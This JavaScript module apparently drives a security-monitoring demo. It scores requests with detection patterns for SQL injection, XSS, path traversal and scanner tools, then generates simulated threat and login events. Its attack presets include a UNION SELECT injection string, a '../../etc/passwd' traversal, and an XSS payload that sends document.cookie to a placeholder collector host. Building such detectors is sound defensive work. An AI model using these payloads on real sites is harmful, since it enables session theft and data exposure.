export function analyzePayloadAndBehavior(input, settings = { bruteForceThreshold: 5 }) {
  const payload = String(input.payload || '');
  const ua = String(input.userAgent || '');
  const ip = String(input.ip || '').trim();
  const endpoint = String(input.endpoint || '/').trim();
  const attempts = Number(input.attempts || 0);
  const distanceKm = Number(input.distanceKm || 0);
  const hour = Number.isFinite(input.hour) ? input.hour : new Date().getHours();

  let score = 8;
  const signals = [];
  let classification = 'Suspicious Activity';

  if (/(\bunion\b|\bselect\b.*\bfrom\b|'\s*or\s*'1'='1|--\s*$|;\s*drop\s+table)/i.test(payload)) {
    score += 48;
    signals.push('SQL Injection Pattern Detected');
    classification = 'SQL Injection';
  }

  if (/(<script\b|onerror\s*=|onload\s*=|javascript:|document\.cookie)/i.test(payload)) {
    score += 40;
    signals.push('Cross-Site Scripting (XSS) Payload');
    if (classification === 'Suspicious Activity') {
      classification = 'Reflected XSS Probe';
    }
  }

  if (/(\.\.\/|\.\.\\|\/etc\/passwd|\/etc\/shadow|win\.ini)/i.test(payload)) {
    score += 42;
    signals.push('Directory / Path Traversal Sequence');
    if (classification === 'Suspicious Activity') {
      classification = 'Path Traversal';
    }
  }

  if (/(\bcurl\/|\bwget\/|sqlmap|nikto|nuclei|python-requests|gobuster|nmap)/i.test(ua)) {
    score += 22;
    signals.push('Automated Security Scanner or Script UA');
  }

  if (attempts >= (settings.bruteForceThreshold || 5)) {
    score += Math.min(35, 15 + attempts * 2);
    signals.push(`High-Velocity Auth Burst (${attempts} failed attempts)`);
    if (classification === 'Suspicious Activity') {
      classification = 'Brute Force / Credential Stuffing';
    }
  }

  if (distanceKm >= 800) {
    score += 34;
    signals.push(`Impossible Travel Geo-Velocity (${distanceKm.toLocaleString()} km)`);
    if (classification === 'Suspicious Activity') {
      classification = 'Anomalous Login Pattern';
    }
  }

  if (hour >= 0 && hour <= 5) {
    score += 10;
    signals.push('Off-Hours Activity Window (00:00-05:59)');
  }

  if (/^(185\.220\.|45\.155\.|91\.132\.)/.test(ip)) {
    score += 18;
    signals.push('High-Risk Proxy / Tor Exit Reputation');
  }

  if (/(\/\.env|\/wp-admin|\/phpmyadmin|\/actuator)/i.test(endpoint)) {
    score += 16;
    signals.push('Sensitive Endpoint Probing');
    if (classification === 'Suspicious Activity') {
      classification = 'Reconnaissance Scan';
    }
  }

  const riskScore = Math.min(99, Math.max(5, Math.round(score)));
  const severity =
    riskScore >= 85 ? 'Critical' :
    riskScore >= 65 ? 'High' :
    riskScore >= 40 ? 'Medium' : 'Low';

  const confidence = Math.min(99, 62 + signals.length * 9);

  if (signals.length === 0) {
    signals.push('Baseline Behavioral Check Passed');
  }

  const recommendationMap = {
    'SQL Injection': 'Block source IP, sanitize SQL bindings with parameterized queries, and audit database query logs.',
    'Reflected XSS Probe': 'Encode untrusted output, enforce strict Content-Security-Policy, and inspect session cookie flags.',
    'Path Traversal': 'Reject relative path segments, resolve canonical file paths, and lock down static file handlers.',
    'Brute Force / Credential Stuffing': 'Apply progressive rate-limiting, enforce MFA step-up, and temporarily lock targeted accounts.',
    'Anomalous Login Pattern': 'Revoke active session tokens, require hardware/TOTP MFA verification, and notify the account owner.',
    'Reconnaissance Scan': 'Confirm sensitive routes return 404/403 and monitor IP for follow-up exploitation attempts.',
    'Suspicious Activity': 'Continue passive monitoring and correlate with adjacent endpoint logs.'
  };

  return {
    riskScore,
    severity,
    confidence,
    classification,
    signals,
    recommendation: recommendationMap[classification] || recommendationMap['Suspicious Activity']
  };
}

const ATTACK_PRESETS = {
  sqli: {
    ip: '185.220.101.42',
    endpoint: '/api/v1/orders/lookup',
    userAgent: 'sqlmap/1.8.2',
    payload: "order_id=1042' UNION SELECT table_name, column_name FROM information_schema.columns--",
    attempts: 2
  },
  xss: {
    ip: '103.145.12.77',
    endpoint: '/app/profile/bio',
    userAgent: 'Mozilla/5.0 Chrome/123.0',
    payload: 'bio=<img src=x onerror="fetch(\'https://collector.invalid/k?\'+document.cookie)">',
    attempts: 1
  },
  traversal: {
    ip: '45.155.205.19',
    endpoint: '/api/v1/reports/export',
    userAgent: 'curl/8.5.0',
    payload: 'template=../../../../etc/passwd',
    attempts: 1
  },
  ddos: {
    ip: '91.132.147.88',
    endpoint: '/api/v1/auth/token',
    userAgent: 'python-requests/2.31.0',
    payload: '{"grant_type":"password","username":"admin"}',
    attempts: 18
  }
};

export function generateSimulatedAttack(kind, settings) {
  const preset = ATTACK_PRESETS[kind] || ATTACK_PRESETS.sqli;
  const analysis = analyzePayloadAndBehavior(preset, settings);
  const autoMitigated = settings.autoMitigate && analysis.riskScore >= settings.autoMitigateScore;

  return {
    id: `thr-${Date.now().toString().slice(-6)}`,
    timestamp: new Date().toISOString(),
    severity: analysis.severity,
    classification: analysis.classification,
    sourceIp: preset.ip,
    endpoint: preset.endpoint,
    payload: preset.payload,
    userAgent: preset.userAgent,
    riskScore: analysis.riskScore,
    confidence: analysis.confidence,
    status: autoMitigated ? 'Mitigated' : 'Open',
    signals: analysis.signals,
    recommendation: analysis.recommendation
  };
}

export function generateSimulatedLogin(kind, settings) {
  if (kind === 'impossible_travel') {
    const analysis = analyzePayloadAndBehavior({
      ip: '198.51.100.89',
      endpoint: '/api/v1/auth/sso',
      attempts: 1,
      distanceKm: 7420,
      userAgent: 'Mozilla/5.0 (X11; Linux x86_64)',
      hour: 2
    }, settings);
    return {
      id: `log-${Date.now().toString().slice(-6)}`,
      timestamp: new Date().toISOString(),
      user: 'rohan.verma@corp.local',
      ip: '198.51.100.89',
      location: 'Warsaw, PL (prev: Pune, IN)',
      device: 'Linux / Chrome 124',
      signals: analysis.signals,
      riskScore: analysis.riskScore,
      decision: analysis.riskScore >= 75 ? 'Blocked' : 'MFA Challenge'
    };
  }

  if (kind === 'brute_force') {
    const analysis = analyzePayloadAndBehavior({
      ip: '91.132.147.88',
      endpoint: '/api/v1/auth/login',
      attempts: 12,
      distanceKm: 0,
      userAgent: 'python-requests/2.31.0'
    }, settings);
    return {
      id: `log-${Date.now().toString().slice(-6)}`,
      timestamp: new Date().toISOString(),
      user: 'ops-admin@corp.local',
      ip: '91.132.147.88',
      location: 'Bucharest, RO',
      device: 'Python-Requests / Automated',
      signals: analysis.signals,
      riskScore: analysis.riskScore,
      decision: 'Blocked'
    };
  }

  return {
    id: `log-${Date.now().toString().slice(-6)}`,
    timestamp: new Date().toISOString(),
    user: 'ananya.rao@corp.local',
    ip: '172.58.92.41',
    location: 'Bengaluru, IN',
    device: 'macOS / Safari 17.4',
    signals: ['Baseline Verified'],
    riskScore: 10,
    decision: 'Allowed'
  };
}

export function generateRandomTelemetry(settings) {
  const roll = Math.random();
  if (roll < 0.45) {
    const kinds = ['sqli', 'xss', 'traversal', 'ddos'];
    const pick = kinds[Math.floor(Math.random() * kinds.length)];
    return { type: 'threat', item: generateSimulatedAttack(pick, settings) };
  }
  const loginKinds = ['normal', 'normal', 'impossible_travel', 'brute_force'];
  const pick = loginKinds[Math.floor(Math.random() * loginKinds.length)];
  return { type: 'login', item: generateSimulatedLogin(pick, settings) };
}
